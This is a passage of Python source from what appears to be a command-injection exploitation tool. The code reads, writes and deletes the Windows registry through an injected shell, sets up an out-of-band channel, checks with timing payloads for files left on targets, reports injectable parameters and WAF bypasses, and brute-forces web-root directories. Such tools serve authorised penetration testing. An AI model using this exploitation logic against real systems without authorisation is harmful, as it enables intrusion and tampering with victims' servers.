  elif shell and any(phrase.lower() in str(shell).lower() for phrase in settings.REG_VALUE_NOT_FOUND):
    # Nothing was deleted because there was nothing there, which the target said rather than left open.
    warn_msg = "The target has no registry " + target + " to delete."
    settings.print_data_to_stdout(settings.print_warning_msg(warn_msg))
  else:
    warn_msg = "The registry " + target + " does not appear to have been deleted. "
    warn_msg += "This could mean it does not exist, or you do not have permission to delete it."
    settings.print_data_to_stdout(settings.print_warning_msg(warn_msg))

"""
Run the standard registry-access checks via the given execute_cmd(cmd) -> output callback - the shared logic behind any module's own registry-access entry point (see shellshock.py).
"""
def run_registry_access(execute_cmd, filename):
  ran = False

  if settings.TARGET_OS != settings.OS.WINDOWS and (menu.options.reg_read or menu.options.reg_add or menu.options.reg_del):
    warn_msg = "The registry access options only apply to a Windows target, so they are skipped here."
    settings.print_data_to_stdout(settings.print_warning_msg(warn_msg))
    settings.REGISTRY_ACCESS_DONE = True
    return

  if menu.options.reg_add:
    ran = True
    cmd, key, value = registry_write_cmd()
    shell = execute_cmd(cmd)
    written = registry_write_status(shell, key, value)
    if written and menu.options.cleanup:
      cleanup_registry_value(execute_cmd, key, value)

  if menu.options.reg_read:
    ran = True
    cmd, key, value = registry_read_cmd()
    shell = execute_cmd(cmd)
    registry_read_status(shell, key, value, filename)

  if menu.options.reg_del:
    ran = True
    cmd, key, value = registry_delete_cmd()
    shell = execute_cmd(cmd)
    registry_delete_status(shell, key, value)

  if ran:
    settings.REGISTRY_ACCESS_DONE = True

# Mark which HTTP header the payload is going into.
def define_vulnerable_http_header(http_header_name):
  if http_header_name == settings.USER_AGENT.lower():
    settings.USER_AGENT_INJECTION = True
  elif http_header_name == settings.REFERER.lower():
    settings.REFERER_INJECTION = True
  elif http_header_name == settings.HOST.lower():
    settings.HOST_INJECTION = True
  return http_header_name

"""
Whether the target actually serves requests concurrently. Parallel timing requests that queue
behind each other make every response look delayed, which silently corrupts a retrieval.

'None' where that could not be measured at all - nothing answered, or the threads this needs are not
there - which is neither of the two answers: claiming the target serves them is a claim nothing was
seen to support, and claiming it does not is just as unseen.
"""
def target_serves_concurrently(url, http_request_method, workers):
  try:
    import concurrent.futures
  except ImportError:
    return None
  sample = lambda _=None: requests.quick_response_time_sample(url, http_request_method)
  # Opening the connections is paid for before either half is timed, so the half that runs second
  # does not simply inherit what the first one warmed up.
  for _ in range(2):
    sample()
  # Enough of them that the two halves differ by more than the cost of starting the workers: a
  # handful of answers on a quick target is over in the time that costs on its own.
  count = max(workers, settings.CONCURRENCY_PROBE_REQUESTS)
  # Both halves are measured the same way, over the same number of requests. Timing one request and
  # multiplying counts the cost of setting the others up as if it were the target's, which on a fast
  # target is the larger half - and every such target then reads as one that answers them in turn.
  start = time.time()
  answered = [_ for _ in (sample() for _ in range(count)) if _ is not None]
  one_after_another = time.time() - start
  if not answered:
    return None
  start = time.time()
  with concurrent.futures.ThreadPoolExecutor(max_workers=workers) as executor:
    list(executor.map(sample, range(count)))
  all_at_once = time.time() - start
  # Too quick either way to tell the two apart. Whether the answers can really be told apart under
  # concurrency is settled later anyway, on payloads that carry a delay of their own.
  if one_after_another < settings.CONCURRENCY_PROBE_FLOOR:
    return True
  # Two workers can do no better than half, so the line sits above it - three or more have room below.
  return all_at_once < one_after_another * max(0.5, 1.5 / workers)

"""
Decide whether persistent (Keep-Alive) connections are used.
"""
def init_keep_alive():
  reason = None
  if menu.options.no_keep_alive:
    settings.KEEP_ALIVE = False
    return
  if menu.options.http10:
    reason = "the HTTP/1.0 protocol"
  elif menu.options.chunked:
    reason = "chunked transfer-encoding"
  elif menu.options.proxy or menu.options.tor:
    reason = "a proxy"
  elif menu.options.auth_cred and menu.options.auth_type and menu.options.auth_type.lower() == settings.AUTH_TYPE.DIGEST:
    reason = "digest authentication"

  settings.KEEP_ALIVE = reason is None
  if reason and settings.VERBOSITY_LEVEL != 0:
    debug_msg = "Persistent (Keep-Alive) connections were disabled (incompatible with " + reason + ")."
    settings.print_data_to_stdout(settings.print_debug_msg(debug_msg))

"""
Bring the out-of-band channel up, once, on first use.
"""
def init_oob_channel():
  if settings.OOB_CHANNEL is not None:
    return settings.OOB_CHANNEL
  settings.OOB_SERVER = menu.options.oob_server or ""
  settings.OOB_TOKEN = menu.options.oob_token or ""
  if menu.options.oob_transport:
    from src.core.techniques.oob import oob_payloads as oob_payloads
    transport = str(menu.options.oob_transport).strip().lower()
    known = oob_payloads.WINDOWS_TRANSPORTS if settings.TARGET_OS == settings.OS.WINDOWS else oob_payloads.UNIX_TRANSPORTS
    if transport not in known:
      err_msg = "The option '--oob-transport' takes one of: " + ", ".join("'" + _ + "'" for _ in known) + "."
      settings.print_data_to_stdout(settings.print_critical_msg(err_msg))
      raise SystemExit(settings.EXIT_FAILURE)
    settings.OOB_TRANSPORT = transport
  for option, attribute in (("--oob-timeout", "OOB_TIMEOUT"), ("--oob-poll", "OOB_POLL_INTERVAL")):
    value = menu.options.oob_timeout if attribute == "OOB_TIMEOUT" else menu.options.oob_poll
    try:
      value = int(value)
    except (TypeError, ValueError):
      value = 0
    if value < 1:
      err_msg = "The option '" + option + "' must be a positive integer number of seconds."
      settings.print_data_to_stdout(settings.print_critical_msg(err_msg))
      raise SystemExit(settings.EXIT_FAILURE)
    setattr(settings, attribute, value)

  # A wait can only observe an interaction if a poll falls inside it, after the interaction lands.
  # Polling no more often than the wait would leave that to chance, and a missed one is not a slow
  # result but a lost finding - '--smart' drops the parameter on a negative heuristic.
  if settings.OOB_POLL_INTERVAL * 2 > settings.OOB_TIMEOUT:
    adjusted = max(1, settings.OOB_TIMEOUT // 2)
    if adjusted != settings.OOB_POLL_INTERVAL:
      warn_msg = "Polling every " + str(settings.OOB_POLL_INTERVAL) + " second"
      warn_msg += "s"[settings.OOB_POLL_INTERVAL == 1:]
      warn_msg += " is too seldom for a " + str(settings.OOB_TIMEOUT) + "-second wait, so "
      warn_msg += "interactions could be missed. Polling every " + str(adjusted) + " second"
      warn_msg += "s"[adjusted == 1:] + " instead."
      settings.print_data_to_stdout(settings.print_warning_msg(warn_msg))
      settings.OOB_POLL_INTERVAL = adjusted

  from src.core.oob import provider
  channel = provider.build()
  try:
    channel.start()
  except SystemExit:
    raise
  except Exception as err:
    err_msg = provider.tls_error(err) or ("Unable to reach the out-of-band server (" + str(err) + ").")
    settings.print_data_to_stdout(settings.print_critical_msg(err_msg))
    raise SystemExit(settings.EXIT_FAILURE)
  settings.OOB_CHANNEL = channel
  # The server is reached over both, so what the payloads use is the target's side of the choice:
  # a host with no TLS of its own, or one that only lets 443 out, needs the other one.
  settings.OOB_SCHEME = channel.scheme
  settings.OOB_PORT = getattr(channel, "port", None)
  if menu.options.oob_scheme:
    scheme = str(menu.options.oob_scheme).strip().lower().rstrip(":/")
    if scheme not in ("http", "https"):
      err_msg = "The option '--oob-scheme' takes either 'http' or 'https'."
      settings.print_data_to_stdout(settings.print_critical_msg(err_msg))
      raise SystemExit(settings.EXIT_FAILURE)
    settings.OOB_SCHEME = scheme
  settings.OOB_IGNORE_TIMEOUT = True
  notice = channel.server_notice()
  if notice:
    settings.print_data_to_stdout(settings.print_info_msg(notice))
  return channel

"""
Tear the out-of-band channel down.
"""
def close_oob_channel():
  if settings.OOB_CHANNEL is not None:
    if not settings.OOB_CHANNEL.seen_any and settings.OOB_STATE is not True:
      warn_msg = "No interaction of any kind reached the out-of-band server, so the channel itself "
      warn_msg += "was never proven to work. Check the target's egress and the channel's settings."
      settings.print_data_to_stdout(settings.print_warning_msg(warn_msg))
    settings.OOB_CHANNEL.stop()
    settings.OOB_CHANNEL = None

"""
Apply the optimization switches ('-o').
"""
def set_optimize():
  # Persistent connections are already on by default, so only the thread count is left.
  if menu.options.optimize and menu.options.threads is None:
    menu.options.threads = settings.OPTIMIZE_THREADS
    if settings.VERBOSITY_LEVEL != 0:
      debug_msg = "Setting '--threads' to " + str(settings.OPTIMIZE_THREADS) + ", used indirectly by switch '-o'."
      settings.print_data_to_stdout(settings.print_debug_msg(debug_msg))
  if menu.options.threads is None:
    menu.options.threads = 1

"""
Check for wrong flags
"""
def check_wrong_flags():
  if settings.TARGET_OS == settings.OS.WINDOWS:
    if menu.options.is_root :
      warn_msg = "Identified the target as Windows. Switching "
      warn_msg += "'--is-root' to '--is-admin'."
      settings.print_data_to_stdout(settings.print_warning_msg(warn_msg))
    if menu.options.passwords:
      warn_msg = "The '--passwords' switch is not yet supported on Windows targets."
      settings.print_data_to_stdout(settings.print_warning_msg(warn_msg))
  else:
    if menu.options.is_admin :
      warn_msg = "Identified the target as Unix-like. Switching "
      warn_msg += "'--is-admin' to '--is-root'. "
      settings.print_data_to_stdout(settings.print_warning_msg(warn_msg))

"""
Set writable path name
"""
def setting_writable_dir(path):
    if settings.VERBOSITY_LEVEL != 0:
      info_msg = "Attempting to create a file in directory '" + path
      info_msg += "' for execution output. "
      settings.print_data_to_stdout(settings.print_info_msg(info_msg))
    elif not settings.WRITABLE_DIR_ATTEMPT_SAID:
      settings.WRITABLE_DIR_ATTEMPT_SAID = True
      where = settings.WEB_ROOT_CATEGORY_LABEL or "a writable directory"
      info_msg = "Attempting to create a file in " + where + " for execution output."
      settings.print_data_to_stdout(settings.print_info_msg(info_msg))

"""
Define python working dir (for windows targets)
"""
def define_py_working_dir():
  if settings.TARGET_OS == settings.OS.WINDOWS and menu.options.interpreter:
    while True:
      message = "Do you want to use '" + settings.WIN_PYTHON_INTERPRETER
      message += "' as default Python interpreter on the target host? [Y/n] "
      python_dir = common.read_input(message, default="Y", check_batch=True)
      if python_dir in settings.CHOICE_YES:
        break
      elif python_dir in settings.CHOICE_NO:
        message = "Please specify the full path to the Python interpreter executable (e.g. '"
        message += settings.WIN_CUSTOM_PYTHON_INTERPRETER + "') "
        custom_interpreter = common.read_input(message, default=settings.WIN_CUSTOM_PYTHON_INTERPRETER, check_batch=True)
        # A blank answer keeps the interpreter already in use, which the payloads concatenate as a string.
        if custom_interpreter and custom_interpreter.strip():
          settings.WIN_PYTHON_INTERPRETER = custom_interpreter.strip()
        break
      else:
        common.invalid_option(python_dir)
        pass
    settings.USER_DEFINED_PYTHON_DIR = True

"""
Checks for identified vulnerable parameter
"""
def identified_vulnerable_param(url, technique, injection_type, vuln_parameter, payload, http_request_method, filename, counter, title=None):
  # Check injection state
  settings.DETECTION_PHASE = False
  settings.EXPLOITATION_PHASE = True
  if settings.COOKIE_INJECTION is True:
    header_name = settings.SINGLE_WHITESPACE + settings.COOKIE
    found_vuln_parameter = vuln_parameter
    the_type = " parameter"

  elif settings.USER_AGENT_INJECTION is True:
    header_name = settings.SINGLE_WHITESPACE + settings.USER_AGENT
    found_vuln_parameter = ""
    the_type = " HTTP header"

  elif settings.REFERER_INJECTION is True:
    header_name = settings.SINGLE_WHITESPACE + settings.REFERER
    found_vuln_parameter = ""
    the_type = " HTTP header"

  elif settings.HOST_INJECTION is True:
    header_name = settings.SINGLE_WHITESPACE + settings.HOST
    found_vuln_parameter = ""
    the_type = " HTTP header"

  elif settings.CUSTOM_HEADER_INJECTION is True:
    header_name = settings.SINGLE_WHITESPACE + settings.CUSTOM_HEADER_NAME
    found_vuln_parameter = ""
    the_type = " HTTP header"

  else:
    header_name = ""
    the_type = " parameter"
    # Check if defined POST data
    if not settings.USER_DEFINED_POST_DATA or settings.IGNORE_USER_DEFINED_POST_DATA:
      found_vuln_parameter = parameters.vuln_GET_param(url)
    else :
      found_vuln_parameter = vuln_parameter

  if len(found_vuln_parameter) != 0 :
    found_vuln_parameter = " '" +  found_vuln_parameter + Style.RESET_ALL  + Style.BRIGHT + "'"

  announce_vulnerable_finding(filename, injection_type, technique, the_type, header_name, http_request_method, vuln_parameter, payload, counter, title=title)

"""
Drop the "command injection"/"injection" filler word from a technique name, for the terse
inline "appears to be injectable via ..." message - the stored/summary form keeps it.
"""
def short_technique_label(technique):
  return technique_display_name(technique).replace("command injection ", "").replace("injection ", "")

"""
Full label of a technique, with the sink it reached - "results-based classic command injection technique".
"""
def technique_label(injection_type, technique):
  name = short_technique_label(technique)
  if name.endswith(" technique"):
    name = name[:-len(" technique")]
  # The channel belongs with the technique's own name, ahead of the injection type.
  if technique == settings.INJECTION_TECHNIQUE.OOB and oob_channel_label():
    name += " (" + oob_channel_label() + ")"
  # The technique leads, because it says how the result came back; the type names only the sink.
  return name + settings.SINGLE_WHITESPACE + injection_type + " technique"

"""
Display name of a technique - a "/tmp/" output file is a file-based mechanism, not its own technique.
"""
def technique_display_name(technique):
  if technique == settings.INJECTION_TECHNIQUE.TEMP_FILE_BASED:
    return settings.INJECTION_TECHNIQUE.FILE_BASED
  # Reaching an evaluation sink is not a technique of its own - it is the results-based one aimed
  # at different code, and the injection type is what says which sink was reached.
  if technique == settings.INJECTION_TECHNIQUE.DYNAMIC_CODE:
    return settings.INJECTION_TECHNIQUE.RESULTS_BASED
  return technique

"""
Record a newly-identified injectable finding to the log file and terminal - the shared tail of identified_vulnerable_param() above, reusable by modules (see shellshock.py) with their own header_name/the_type.
"""
def announce_vulnerable_finding(filename, injection_type, technique, the_type, header_name, http_request_method, vuln_parameter, payload, counter, type_prefix="", decode_payload=True, title=None):
  # A Cookie finding is still sent over a real GET/POST on the wire - 'http_request_method' is that
  # verb, not what to call the finding. Only a plain GET/POST parameter has no 'header_name' of its
  # own and is left to that verb; a header finding already took the branch above.
  if "header" in the_type.lower():
    display_method = "HTTP Header"
  elif header_name.strip():
    display_method = header_name.strip()
  # A parameter of the address is named so even when the request is not a GET, or it is read as one of the body's.
  elif settings.INJECTION_PLACE == settings.HTTPMETHOD.GET:
    display_method = settings.HTTPMETHOD.GET
  else:
    display_method = http_request_method
  logs.add_finding(filename, injection_type, technique, display_method, vuln_parameter, payload, title)

  if not settings.LOAD_SESSION:
    if settings.VERBOSITY_LEVEL == 0:
      settings.print_data_to_stdout(settings.SINGLE_WHITESPACE)

  # Said first where this is the finding that gets a blocked run past its WAF/IPS, so the two read
  # as cause then effect rather than the bypass note trailing behind the finding it explains.
  if settings.WAF_ENABLED and settings.WAF_EVASION_APPLIED and not settings.WAF_BYPASS_CONFIRMED:
    settings.WAF_BYPASS_CONFIRMED = True
    info_msg = "Bypassed the WAF/IPS by using the '" + settings.WAF_EVASION_APPLIED.replace(",", "', '") + "' tamper scripts."
    settings.print_data_to_stdout(settings.print_info_msg(info_msg))

  info_msg = settings.CHECKING_PARAMETER + " appears to be injectable via " + type_prefix + technique_label(injection_type, technique)
  oracle_hint = boolean_oracle_hint(technique)
  info_msg += (" (with " + oracle_hint + ")" if oracle_hint else "") + "."
  settings.print_data_to_stdout(settings.print_bold_info_msg(info_msg))
  """
  Said where a shell answered the same parameter that an evaluated sink was just confirmed on.

  The command substitution an evaluated payload reaches the system through - backticks, '$()' - is
  read the same way by a shell, so a target that evaluates nothing at all still runs it and still
  writes the file or waits the delay the technique was looking for. The finding is real either way;
  which of the two it is, this cannot tell apart, and reported as code injection on its own it names
  the wrong one for a sink that only ever reached '/bin/sh'.

  Said only where nothing identified an interpreter: a sink that answered the language's own probe,
  or complained in its own words, has evidence of evaluating for itself, and a shell reachable from
  inside it is what an evaluated payload is expected to reach - not a reason to doubt the finding.
  """
  if menu.options.eval_sink and settings.IDENTIFIED_COMMAND_INJECTION and not settings.EVAL_OVER_SHELL_SAID \
     and not (settings.IDENTIFIED_EVAL_PROBE or settings.IDENTIFIED_WARNINGS):
    settings.EVAL_OVER_SHELL_SAID = True
    warn_msg = "A command shell answered this parameter as well, and the payload's own command "
    warn_msg += "substitution is read the same way by one - so this may be command injection rather "
    warn_msg += "than code injection. Re-run without '--eval' to tell them apart."
    settings.print_data_to_stdout(settings.print_warning_msg(warn_msg))
  announce_leftover_file(technique)
  decoded_payload = str(url_decode(payload)) if decode_payload else payload
  # Reported as the request proved it, which is after every script that rewrites a payload's text.
  decoded_payload = payload_as_sent(decoded_payload)
  if not settings.LOAD_SESSION:
    settings.CONFIRMED_INJECTION_POINTS.append((technique, injection_type, vuln_parameter, payload_with_own_value(decoded_payload), display_method, settings.TOTAL_OF_REQUESTS, title))

"""
Whether a temporary file is still on the target, or None where the target did not tell. The directory it was
written to is asked for first: only where that delays does the file not delaying mean that it is gone.
Asked about several files, it answers whether any of them is.
"""
def temp_file_left(separator, prefix, suffix, whitespace, http_request_method, url, vuln_parameter, *written, known=None):
  if settings.TARGET_OS == settings.OS.WINDOWS:
    return None
  known = known or written[0][:written[0].rfind("/") + 1] or "/"
  # A pipe's payload negates the condition it is given, and a negation reaches only the first of several tests.
  joined = " " if menu.options.eval_sink else " -a ! -e " if separator in ("|", "||") else " -o -e "
  was = settings.TIME_RELATED_ATTACK
  settings.TIME_RELATED_ATTACK = True
  try:
    timesec = time_related_timesec()
    answers = []
    for path in (known, joined.join(written)):
      payload = tempfile_based_payloads().condition_check(separator, "-e " + path, timesec, http_request_method)
      if payload is None:
        return None
      exec_time = requests.perform_injection(prefix, suffix, whitespace, payload, vuln_parameter, http_request_method, url)[0]
      if exec_time is None:
        return None
      answers.append(time_related_shell(exec_time, timesec))
      if not answers[0]:
        return None
    return bool(answers[1])
  finally:
    settings.TIME_RELATED_ATTACK = was

# What an address answers with, or None where it answers with an error or not at all.
def page_at(address):
  request = _urllib.request.Request(address)
  headers.do_check(request)
  response = requests.get_request_response(request)
  return None if not response or isinstance(response, bool) else response.read()

# A name of the same shape as an output file's, never written on the target.
def unwritten_name(name):
  return "".join(random.choice(string.ascii_uppercase) for _ in range(len(name) + 1))

"""
Whether the output file still answers on its URL. Only the file-based technique has one to ask, so
anything else is reported as unconfirmed rather than guessed at.
"""
def output_file_still_served():
  if not settings.DEFINED_WEBROOT:
    return False
  """
  Asked as a request of its own, because what it is looking for is the answer every other request
  is warned about: a file that has been deleted is not found, and a '404' here is the delete having
  taken rather than the target interfering with anything.
  """
  settings.set_side_request("file_check", True)
  served = None
  try:
    served = page_at(settings.DEFINED_WEBROOT)
    if served is None:
      return False
    name = re.split(r"[\\/]", settings.CUSTOM_FILENAME or "")[-1].split(".")[0]
    if not name or name not in settings.DEFINED_WEBROOT or not served.strip():
      return True
    # A target answering every address answers this one too, so a file never written is asked for the same way.
    unwritten = unwritten_name(name)
    answer = page_at(settings.DEFINED_WEBROOT.replace(name, unwritten))
    return answer is None or answer.replace(unwritten.encode(), b"") != served.replace(name.encode(), b"")
  except Exception:
    return served is not None
  finally:
    settings.set_side_request("file_check", False)

"""
Name the file this technique leaves in the target's document root, and the URL it answers on - it is
written there to carry the command output and is not removed on its own.
"""
def announce_leftover_file(technique):
  if technique != settings.INJECTION_TECHNIQUE.FILE_BASED or not settings.DEFINED_WEBROOT:
    return
  # The name it was written under, which a URL serving it through a script does not carry.
  written = settings.WEB_ROOT + (settings.CUSTOM_FILENAME or settings.DEFINED_WEBROOT.split("/")[-1])
  if written not in settings.LEFTOVER_FILES:
    settings.LEFTOVER_FILES.append(written)

"""
Drop a file from the leftovers, once it has actually been taken off the target - otherwise the run
ends by naming a file it has just removed.
"""
def forget_leftover_file(name):
  for left in list(settings.LEFTOVER_FILES):
    if left == name or left.endswith("/" + name) or left.endswith("\\" + name):
      settings.LEFTOVER_FILES.remove(left)

"""
Whether the file holds the printing command beside the marker, which a command that ran does not leave.
Read by its letters and digits alone, since a page that takes characters out leaves 'printf{IFS}' of a
'printf${IFS}'.
"""
def payload_only_printed(page, marker):
  for before in str(page).split(marker)[:-1]:
    if re.search(r"(?:printf|echo)(?:IFS)?\d{0,12}\Z", re.sub(r"[^A-Za-z0-9]", "", before[-80:]), re.I):
      return True
  return False

# Whether a shell reads the path as that one and no other, unquoted as it is written in a command.
def plain_path(path):
  return re.match(r"[\w./~@+:,=-]+\Z", path) is not None

# Remember where an output file was sent. Only a name made up here is, as any other may be the target's own.
def remember_unconfirmed_file(name):
  path = settings.WEB_ROOT + name
  if name == settings.GENERATED_FILENAME and (settings.TARGET_OS == settings.OS.WINDOWS or plain_path(path)):
    settings.UNCONFIRMED_FILES.setdefault(path, settings.FILE_SENT)

"""
Note that an output file is on the target although no command ran. An empty one is told by nothing but its
address answering, so a target that answers every address is told apart by a name never written.
"""
def unconfirmed_file_seen(name, address=None):
  # Seen once it stays where it is, so what answers after another directory was tried is still the first.
  if any(state != settings.FILE_SENT for path, state in settings.UNCONFIRMED_FILES.items() if path.endswith(name)):
    return
  if address:
    path = settings.WEB_ROOT + name
    if settings.UNCONFIRMED_FILES.get(path) != settings.FILE_SENT or address in settings.EMPTY_ADDRESSES_ASKED:
      return
    settings.EMPTY_ADDRESSES_ASKED.append(address)
    settings.set_side_request("file_check", True)
    try:
      stem = name[:-len(settings.OUTPUT_FILE_EXT)]
      answer = page_at(address.replace(stem, unwritten_name(stem)))
      if answer is not None and not answer.strip():
        return
    finally:
      settings.set_side_request("file_check", False)
  settings.UNCONFIRMED_FILES[settings.WEB_ROOT + name] = settings.FILE_SEEN

# Drop files that were removed, or never were there, and list the ones a finding still sees as left behind.
def forget_unconfirmed_files(paths, left=()):
  for path in paths:
    settings.UNCONFIRMED_FILES.pop(path, None)
  settings.LEFTOVER_FILES.extend(path for path in left if path not in settings.LEFTOVER_FILES)

# Remove them through a finding that runs commands, where one was made.
def remove_unconfirmed_files():
  if settings.UNCONFIRMED_FILES and settings.UNCONFIRMED_FILE_REMOVER is not None and settings.TARGET_OS != settings.OS.WINDOWS:
    if settings.VERBOSITY_LEVEL != 0:
      debug_msg = "Cleaning up the files sent to other directories: '" + "', '".join(settings.UNCONFIRMED_FILES) + "'."
      settings.print_data_to_stdout(settings.print_debug_msg(debug_msg))
    settings.UNCONFIRMED_FILE_REMOVER()

# Said once for a parameter that writes files and runs nothing.
def name_seen_files():
  seen = [path for path, state in settings.UNCONFIRMED_FILES.items() if state == settings.FILE_SEEN]
  if seen:
    warn_msg = settings.CHECKING_PARAMETER + " writes files on the target, although no command runs through it. "
    warn_msg += "The file '" + "', '".join(seen) + "' was left there."
    settings.print_data_to_stdout(settings.print_warning_msg(warn_msg))
    settings.UNCONFIRMED_FILES.update((path, settings.FILE_NAMED) for path in seen)

"""
Remove the files this run put on the target, on a way out that can still send requests. Each is taken
off the list before its removal is tried, so a second Ctrl-C does not try it again; one that could not
be removed is named as left behind.
"""
def run_pending_cleanups():
  not_removed = {}
  while settings.PENDING_FILE_CLEANUPS:
    written, cleanup_fn = settings.PENDING_FILE_CLEANUPS.popitem()
    try:
      cleanup_fn()
    except (KeyboardInterrupt, Exception):
      not_removed[written] = cleanup_fn
  if not not_removed:
    try:
      remove_unconfirmed_files()
    except (KeyboardInterrupt, Exception):
      pass
  settings.PENDING_FILE_CLEANUPS.update(not_removed)
  logs.name_files_left_behind()

"""
Finalize injection process
"""
def finalize(exit_loops, no_result, i, total, injection_type, technique, shell):
  if exit_loops is False:
    if settings.VERBOSITY_LEVEL == 0:
      # Finished means a shell was found, or every combination was tried without one.
      done = bool(shell) or (no_result and total and i >= total)
      injection_process(injection_type, technique, done=done, i=i, total=total)
    return True
  else:
    return False

"""
Whether a directory path belongs to the operating system currently in use - a root worked out for
one is not a path on the other, and offering it leads to a write that cannot land.
"""
def web_root_matches_os(path):
  if not path:
    return True
  looks_windows = bool(re.match(r"\A[A-Za-z]:[\\/]", path))
  return looks_windows == (settings.TARGET_OS == settings.OS.WINDOWS)

"""
Normalize a directory path for the target OS
"""
def normalize_target_dir(path):
  if not path:
    return path
  if settings.TARGET_OS == settings.OS.WINDOWS:
    path = path.replace("/", "\\")
    if not path.endswith("\\"):
      path += "\\"
  else:
    path = path.replace("\\", "/")
    if not path.endswith("/"):
      path += "/"
  return path

"""
The directory-named-by-the-target-host candidates a brute-force search tries each prefix under -
'www.example.com' also tries 'example.com', the way a vhost is as likely to be named one as the
other; a bare IP or single-label host (no '.' to drop a label from) tries only itself.
"""
def brute_force_target_names():
  host = settings.TARGET_URL or ""
  if not host:
    return set()
  labels = host.split(".")
  names = {host}
  # A bare IP has no label to drop - '192.168.0' names no host the address does.
  if re.match(r"\A\d{1,3}(?:\.\d{1,3}){3}\Z", host):
    return names
  if labels[0] == "www":
    names.add(".".join(labels[1:]))
    names.add(".".join(labels[1:-1]))
  else:
    names.add(".".join(labels[:-1]))
  names.discard("")
  return names

"""
Every prefix/suffix combination worth trying blind - '--web-root'(interactive)'s 4th menu choice -
target name substituted in where a prefix asks for one, nearest (most likely) first.
"""
def brute_force_web_roots():
  sep = "\\" if settings.TARGET_OS == settings.OS.WINDOWS else "/"
  prefixes = settings.BRUTE_DOC_ROOT_PREFIXES.get(settings.TARGET_OS, settings.BRUTE_DOC_ROOT_PREFIXES[settings.OS.UNIX])
  names = brute_force_target_names()
  candidates = []
  for prefix in prefixes:
    resolved = [prefix.replace(settings.DOC_ROOT_TARGET_MARK, name) for name in names] if settings.DOC_ROOT_TARGET_MARK in prefix else [prefix]
    for base in resolved:
      for suffix in settings.BRUTE_DOC_ROOT_SUFFIXES:
        item = (base + sep + suffix) if suffix else base
        if item not in candidates:
          candidates.append(item)

  info_msg = "Using generated directory list: " + ", ".join(candidates)
  settings.print_data_to_stdout(settings.print_info_msg(info_msg))

  message = "Use any additional custom directories? [Enter for none] "
  extra = common.read_input(message, default="", check_batch=True)
  if extra:
    candidates.extend(path.strip() for path in extra.split(",") if path.strip())
  return candidates

"""
Resolve a numbered-menu answer: '--answers' is matched against the full question text - every
option's own words, not just the bare prompt actually shown - so that an answer can be written
against any part of what was asked, while what the operator sees stays the short, single-line,
readline-safe prompt handed in as 'prompt'.
"""
def resolve_menu_choice(full_text, prompt, default):
  if settings.ANSWERS and any(_ in settings.ANSWERS for _ in ",="):
    for question, answer in common.answer_items():
      if answer and question.lower() in full_text.lower():
        settings.print_data_to_stdout(settings.print_message(prompt + str(answer)))
        return answer
  return common.read_input(prompt, default=default, check_batch=True)

"""
The directory-choice menu offered once a usable web root could not be worked out on its own - the
same four choices every time: a short list of common locations, directories named by hand, a file
listing them, or a brute-force sweep of likely ones - returning however many candidates that choice
produced, nearest (most likely) first.
"""
def choose_web_root_candidates():
  """
  Asked once and held for the target.

  A retry that applies a tamper script does need the candidates walked again - what a filtered pass
  gave up on says nothing about how the same directories answer a payload shaped differently. The
  operator's answer is not part of that: which directories to try is a fact about the target, not
  about the payload that happened to reach them, and asking for it again on every pass makes the
  same question look unanswered.
  """
  if settings.WEB_ROOT_CHOICE is None:
    candidates = _ask_web_root_candidates()
    settings.WEB_ROOT_CHOICE = (list(candidates), settings.WEB_ROOT_CATEGORY_LABEL)
  candidates, settings.WEB_ROOT_CATEGORY_LABEL = settings.WEB_ROOT_CHOICE
  return list(candidates)

# The menu itself, asked on behalf of the function above and only while it has no answer yet.
def _ask_web_root_candidates():
  if settings.TARGET_OS == settings.OS.WINDOWS:
    common_roots = list(settings.WINDOWS_DEFAULT_DOC_ROOTS)
  else:
    common_roots = [root.replace(settings.DOC_ROOT_TARGET_MARK, settings.TARGET_URL) for root in settings.LINUX_DEFAULT_DOC_ROOTS]

  # The server's banner may have already guessed one - worth leading with, not worth trusting
  # silently, since a guess is wrong often enough that the menu still belongs in front of it.
  if settings.WEB_ROOT_IS_GUESS and settings.WEB_ROOT and settings.WEB_ROOT not in common_roots:
    common_roots.insert(0, settings.WEB_ROOT)

  # The full list is what gets tried - only a short preview of it is worth putting on one line,
  # or the line wraps wherever the terminal happens to be narrow enough to break it.
  preview = "'" + "', '".join(common_roots[:3]) + "'"
  if len(common_roots) > 3:
    preview += ", ..., " + str(len(common_roots)) + " total"
  # Printed, not folded into the input() prompt below - a prompt with embedded newlines is a
  # known readline weak spot (cursor/width tracking assumes one line), and corrupts on redraw in
  # some terminals. Plain prints have no such tracking to get wrong.
  question = "What do you want to use for the writable directory?"
  options = (
    "[1] Common location(s) (" + preview + ") (default)",
    "[2] Custom location(s)",
    "[3] Custom directory list file",
    "[4] Brute force search",
  )
  settings.print_data_to_stdout(Style.BRIGHT + question + Style.RESET_ALL)
  for option in options:
    settings.print_data_to_stdout(Style.BRIGHT + option + Style.RESET_ALL)
  # '--answers' is matched against the full text above, every option's own words included, while
  # the prompt actually shown stays the bare "> " a rendered multi-line question leaves behind.
  choice = resolve_menu_choice(question + " " + " ".join(options), "> ", "1")

  if choice == "2":
    settings.WEB_ROOT_CATEGORY_LABEL = "custom location(s)"
    message = "Please provide a comma separated list of absolute directory paths"
    given = common.read_input(message, default="", check_batch=True)
    paths = [path.strip() for path in given.split(",") if path.strip()]
    return paths or common_roots

  if choice == "3":
    settings.WEB_ROOT_CATEGORY_LABEL = "directory list file"
    message = "What's the list file location? "
    list_path = common.read_input(message, default="", check_batch=True)
    try:
      return common.load_list_from_file(list_path, "directory list")
    except SystemExit:
      return common_roots

  if choice == "4":
    settings.WEB_ROOT_CATEGORY_LABEL = "brute-forced directory list"
    return brute_force_web_roots()

  settings.WEB_ROOT_CATEGORY_LABEL = "common location(s)"
  return common_roots

"""
What the URL puts between the document root and the script it names - the script's own name dropped,
since a directory URL has none and one that names a script is not part of the directory it sits in.

Both routes below cut a root with this, one off a path the target leaked and one off the directory
it says it runs in, so it is worked out the same way for either rather than twice over.
"""
def url_path_below_web_root(url):
  return re.sub(r"/[^/]*\Z", "", _urllib.parse.urlparse(url).path or "").rstrip("/")

"""
Try to work out the web root from an absolute file path the target has already leaked somewhere
in its own output - a PHP warning naming the script's own path is the most common way - checked
before ever asking the operator, since an answer the target gave itself beats one guessed at. A match
is cut right after whichever generic document-root name (or the target's own hostname) it carries,
the same as the directory the target is actually using is named.
"""
def web_root_from_leaked_path(url):
  try:
    parsed = _urllib.parse.urlparse(url)
    response = get_response(parsed.scheme + "://" + parsed.netloc + "/")
    if response is None or isinstance(response, bool):
      return None
    body = decode_page_body(response.read(), response)
  except Exception:
    return None

